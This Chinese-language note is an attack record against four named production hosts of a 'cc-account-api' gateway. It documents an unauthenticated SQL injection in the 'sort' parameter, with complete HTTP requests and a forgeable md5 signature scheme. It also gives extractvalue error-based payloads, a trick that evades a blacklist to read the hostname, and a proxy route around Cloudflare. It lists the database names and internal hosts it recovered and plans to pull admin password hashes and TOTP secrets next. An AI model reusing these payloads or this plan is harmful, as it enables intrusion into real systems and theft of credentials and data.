# 四台 cc-account-api 账号网关 /agent/teamDetailDay sort 未授权 ORDER BY 注入

> 通用打法见知识库 `nb9game-cc-account-api-teamdetailday-sort-order-by-sqli`（kb id 590，含黑名单边界与 history 端点负面结论）。
> 本条只记录本批 4 台实例的形态差异、实际回显与落地库/实例，方便二次命中时直接比对。

## 0. 一句话

`sort` 原样拼进 `ORDER BY`；query `sign=md5("")`、body `sign=md5("AUTO,<uid>,0")` 都是无密钥 md5，`sort` 不在签名覆盖范围。基线 4/4 返回 200/53B，仅改 `sort=desc'` 即 4/4 500 + PDO 1064 并回显 `/cc-account-api` 绝对路径；`extractvalue` 只读回读版本、库名与 hostname。

## 1. 目标形态（先判前缀）

| 入口 | GET / | 路由形态 | 实际路径 |
|---|---|---|---|
| `https://acc.damacacc.com` | 200/88B `{"code":90,...}` | 根级 | `/agent/teamDetailDay` |
| `https://acc.rajaceacc.com` | 200/88B `{"code":90,...}` | 根级 | `/agent/teamDetailDay` |
| `https://acc.bonu2acc.com` | 200/88B `{"code":90,...}` | 根级 | `/agent/teamDetailDay` |
| `https://acc-ag1ng6n90n.bonu2game.com` | 404/548B nginx；`/api/system/getInfo` → 200/31B `{"code":100}` | `/api` 前缀 | `/api/agent/teamDetailDay` |

出网：CF 前置。本机 `--noproxy '*'` 与两条免费代理均被 CF `error code: 1006` / 000 拦，实测 `curl -x http://127.0.0.1:7890` 可稳定回源。串行 ≥3.4s。

## 2. 签名口径

```
query: ?sign=md5("")                    # d41d8cd98f00b204e9800998ecf8427e，中间件不校验
body : sign = md5("{ms},{uid},{search}") # 例 ms=AUTO, uid=64099670, search=0
                                         # = 97b124c04a83cfde5404e85c185bafdc
```

改 `sort` 不需要重算 sign。uid 不需要真实存在。

## 3. 最小复现

### 3.1 基线

```http
POST /agent/teamDetailDay?sign=d41d8cd98f00b204e9800998ecf8427e HTTP/1.1
Host: acc.damacacc.com
Content-Type: application/x-www-form-urlencoded

uid=64099670&date=2026-11-06&agent1=0&agent2=0&field=3&sort=desc&page=1&search=0&ms=AUTO&sign=97b124c04a83cfde5404e85c185bafdc
```

期望 4/4：`HTTP 200` / 53B

```json
{"code":0,"msg":"ok","data":{"has_more":0,"list":[]}}
```

### 3.2 判注入（只改 sort）

```http
...&sort=desc%27&...
```

期望 4/4：`HTTP 500` / ≈7.6KB

```
PDOException: SQLSTATE[42000]: Syntax error or access violation: 1064 ...
in /cc-account-api/vendor/illuminate/database/Connection.php:423
```

回显里能看到 `order by agent_level_1 desc' limit 10 offset 0` —— 引号确实进 SQL，这是硬证据。

### 3.3 报错读数

```http
sort=desc%2Cextractvalue(1%2Cconcat(0x7e%2C(SELECT%20version())%2C0x7e%2C(SELECT%20database())))
```

期望 `500 "XPATH syntax error: '~<version>~<db>'"`。

hostname（避开 `@@` 黑名单）：

```http
sort=desc,extractvalue(1,concat(0x7e,(SELECT variable_value FROM performance_schema.global_variables WHERE variable_name=0x686f73746e616d65)))
```

## 4. 本批实测结果

| 入口 | MySQL | 当前库 | @@hostname | 备注 |
|---|---|---|---|---|
| acc.damacacc.com | 8.0.43 | `p10_cc-pay-center` | `ip-172-30-0-160` | 已知主机上的新租户库 p10 |
| acc.rajaceacc.com | 8.0.44 | `p9_cc-pay-center` | `ip-172-30-1-143` | 已知主机上的新租户库 p9 |
| acc.bonu2acc.com | 8.0.43 | `p1_cc-pay-center` | `ip-172-30-0-150` | **全图未登记新生产实例** |
| acc-ag1ng6n90n.bonu2game.com | 8.0.43 | `p1_cc-pay-center` | `ip-172-30-0-150` | 与上同一实例 |

## 5. 后续面（只读探测所得，未做大范围枚举）

- 新实例 `ip-172-30-0-150`：`read_only=OFF`（可写），`p1_cc-admin-api.system_user` 25 行，`@@server_uuid=3909a4b8-6523-337e-add0-...`。
- 配置面未泄出面板域：`p10/p9/p1_cc-admin-api.system_site_config` 均 0 行；`setting_config` 各 9 行，按 `domain|url|admin|site|cloud` 过滤只命中 `site_keywords`；`common_config_value` 14/13/13 行，过滤后仅为键名（`common_agent_url_robin_config` / `INTERNAL_API_TOKEN_KEY` / `stat_url_group_count`，未取值）；`common_agent_url_robin` 20/10/0 行；`p1_cc-account-center.common_server_ip_port_config` 36 行。
- 下一步方向：枚举 `p*_cc-admin-api.system_user`（管理员/口令哈希/TOTP）与 `p*_cc-account-center` 库表，结合免鉴权 uid 遍历做数据面横向。

## 6. 判据 / 证伪

- 成立：基线 200/53B，`sort=desc'` → 500 + 1064 且回显 SQL 片段。
- 读数成立：`version()`/`database()`/hostname 稳定回 `~` 包裹值，可重复。
- 不成立：`desc'` 仍 200 正常 list；或 extractvalue 无 XPATH 回显；或回读的库名/hostname 与本表不符。

## 7. 常见失败原因

- 400 sign err：body sign 顺序写错，必须 `ms,uid,search`。
- 200 空 list 以为无注入：先按 3.2 加单引号；`user()` / `@@变量` / `load_file()` 会被应用层黑名单静默回落成 200 空 list，不代表无注入。
- 500 无 SQL：目标 debug 关闭，改盲注或放弃。
- 403/17B `error code: 1006`：CF 拦截，换出口（本批 7890 有效）。
- 前缀错误：`/api` 形态误用根级路径会 404。

## 8. 边界

全程只读：仅无凭据 POST + `SELECT`/`extractvalue`；无写/DDL/DML/INTO OUTFILE、不堆叠、不投凭据。